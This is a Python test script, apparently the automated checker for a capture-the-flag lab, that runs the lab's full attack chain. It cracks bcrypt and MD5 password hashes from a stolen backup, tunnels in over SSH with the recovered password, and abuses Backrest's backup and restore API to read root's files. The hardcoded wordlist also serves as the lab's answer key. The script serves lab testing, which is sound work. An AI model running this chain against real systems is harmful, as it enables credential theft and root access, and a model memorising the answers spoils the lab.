#!/usr/bin/env python3
"""Six-stage player E2E; reuse the already reviewed single-target player harness."""
from __future__ import annotations

import base64
import bcrypt
import io
import json
import os
import subprocess
import tarfile
import time
from urllib.parse import urljoin
from urllib.request import urlopen

import run_e2e as legacy

EXPECTED_DATABASE = os.environ["EXPECTED_DATABASE_FLAG"]
EXPECTED_SNAPSHOT = os.environ["EXPECTED_BACKREST_SNAPSHOT_FLAG"]
STATE = {}


def recover_backrest_password(archive_path):
    """Read the actual Backrest JWT key and recover the real bcrypt credential."""
    with tarfile.open(archive_path, mode="r:*") as archive:
        members = archive.getnames()
        config_name = "backrest/.config/backrest/config.json"
        jwt_name = "backrest/jwt-secret"
        if config_name not in members or jwt_name not in members:
            raise RuntimeError("the Backrest archive is missing its real configuration or JWT signing key")
        jwt_secret = archive.extractfile(jwt_name).read().decode("utf-8").strip()
        if len(jwt_secret) != 64:
            raise RuntimeError("the Backrest JWT signing key is not the expected 64-byte Flag")
        restic_path = archive_path.parent / "restic-from-backup"
        restic_path.write_bytes(archive.extractfile("backrest/restic").read())
        restic_path.chmod(0o755)
        version = subprocess.run(
            [str(restic_path), "version"], capture_output=True, text=True, timeout=15
        )
        if version.returncode != 0 or "restic 0.17.3" not in version.stdout:
            raise RuntimeError("the archived Restic binary is not the pinned 0.17.3 release")
        config = json.loads(archive.extractfile(config_name).read().decode("utf-8"))

    account = next(
        (user for user in config.get("auth", {}).get("users", [])
         if user.get("name") == "backrest_root"),
        None,
    )
    if account is None:
        raise RuntimeError("Backrest backup did not contain the expected account")
    decoded = base64.b64decode(account.get("passwordBcrypt", ""), validate=True)
    for candidate in ["password", "letmein", "!@#$%^", "mattp005numbertwo"]:
        if bcrypt.checkpw(candidate.encode("utf-8"), decoded):
            STATE["backrest_password"] = candidate
            return candidate, jwt_secret
    raise RuntimeError("the Backrest bcrypt digest was not recovered by the E2E wordlist")


legacy.recover_backrest_password = recover_backrest_password
legacy.main()

loot = legacy.CAPTURE.get("loot") or {}
rows = loot.get("rows", [])
if not any(EXPECTED_DATABASE in str(row[0]) for row in rows):
    raise RuntimeError("the database Flag was not recovered from the existing SQLite user table")
print("PASS: database Flag retrieved from a real model-review account in the existing SQLite user table")

gael_row = next((row for row in rows if row[0] == "gael"), None)
if gael_row is None:
    raise RuntimeError("the SQLite result did not contain the original gael account")
gael_password = legacy.crack_md5(gael_row[2])
backrest_password = STATE.get("backrest_password")
if not backrest_password:
    raise RuntimeError("the Backrest credential was not recovered by the real archive analysis")

tunnel = subprocess.Popen(
    [
        "sshpass", "-p", gael_password, "ssh",
        *legacy.ssh_base_options(),
        "-N", "-L", "127.0.0.1:19898:127.0.0.1:9898",
        "gael@" + legacy.TARGET,
    ],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
)
try:
    legacy.wait_for_tunnel(tunnel, 19898)
    login = legacy.connect_post(19898, "/v1.Authentication/Login", {
        "username": "backrest_root",
        "password": backrest_password,
    })
    token = login.get("token")
    if not token:
        raise RuntimeError("the real Backrest authentication endpoint did not return a token")

    plan_id = "artificial-e2e-root-scripts"
    config = legacy.connect_post(19898, "/v1.Backrest/GetConfig", {}, token)
    plans = config.get("plans") or []
    plans.append({"id": plan_id, "repo": "artificial-e2e", "paths": ["/root/scripts"]})
    config["plans"] = plans
    legacy.connect_post(19898, "/v1.Backrest/SetConfig", config, token)
    legacy.connect_post(19898, "/v1.Backrest/Backup", {"value": plan_id}, token)

    snapshot_id = None
    for _ in range(30):
        snapshots = legacy.connect_post(19898, "/v1.Backrest/ListSnapshots", {
            "repoId": "artificial-e2e",
            "planId": plan_id,
        }, token).get("snapshots", [])
        if snapshots:
            snapshot_id = snapshots[-1]["id"]
            break
        time.sleep(1)
    if not snapshot_id:
        raise RuntimeError("Backrest did not create the root-scripts snapshot")

    legacy.connect_post(19898, "/v1.Backrest/Restore", {
        "repoId": "artificial-e2e",
        "planId": plan_id,
        "snapshotId": snapshot_id,
        "path": "/root/scripts",
        "target": "/tmp/artificial-e2e-root-scripts-restore",
    }, token)

    restore_operation = None
    for _ in range(90):
        operations = legacy.connect_post(19898, "/v1.Backrest/GetOperations", {
            "selector": {"planId": plan_id},
            "lastN": 30,
        }, token).get("operations", [])
        restores = [op for op in operations if op.get("operationRestore") is not None]
        if restores:
            candidate = restores[-1]
            if candidate.get("status") in ("STATUS_SUCCESS", 3, "3"):
                restore_operation = candidate
                break
            if candidate.get("status") in ("STATUS_ERROR", 4, "4"):
                raise RuntimeError("Backrest snapshot restore failed: " + str(candidate))
        time.sleep(1)
    if restore_operation is None:
        raise RuntimeError("Backrest snapshot restore did not complete successfully")

    download = legacy.connect_post(19898, "/v1.Backrest/GetDownloadURL", {
        "value": restore_operation["id"],
    }, token)
    download_url = urljoin("http://127.0.0.1:19898/", download.get("value", ""))
    with urlopen(download_url, timeout=40) as response:
        archive_bytes = response.read()
    with tarfile.open(fileobj=io.BytesIO(archive_bytes), mode="r:gz") as archive:
        member = next((name for name in archive.getnames() if name.endswith("config.json")), None)
        if member is None:
            raise RuntimeError("the Backrest snapshot download did not contain config.json")
        snapshot_config = json.loads(archive.extractfile(member).read().decode("utf-8"))
    if snapshot_config.get("audit_reference") != EXPECTED_SNAPSHOT:
        raise RuntimeError("the snapshot Flag was not retrieved through Backrest's real restore/download workflow")
    print("PASS: Backrest Plan/Backup/Snapshot/Restore/signed-download retrieved the snapshot configuration Flag")
finally:
    tunnel.terminate()
    try:
        tunnel.wait(timeout=5)
    except subprocess.TimeoutExpired:
        tunnel.kill()

print("PASS: all six Artificial Flags were verified through the player-facing attack and backup-service paths")
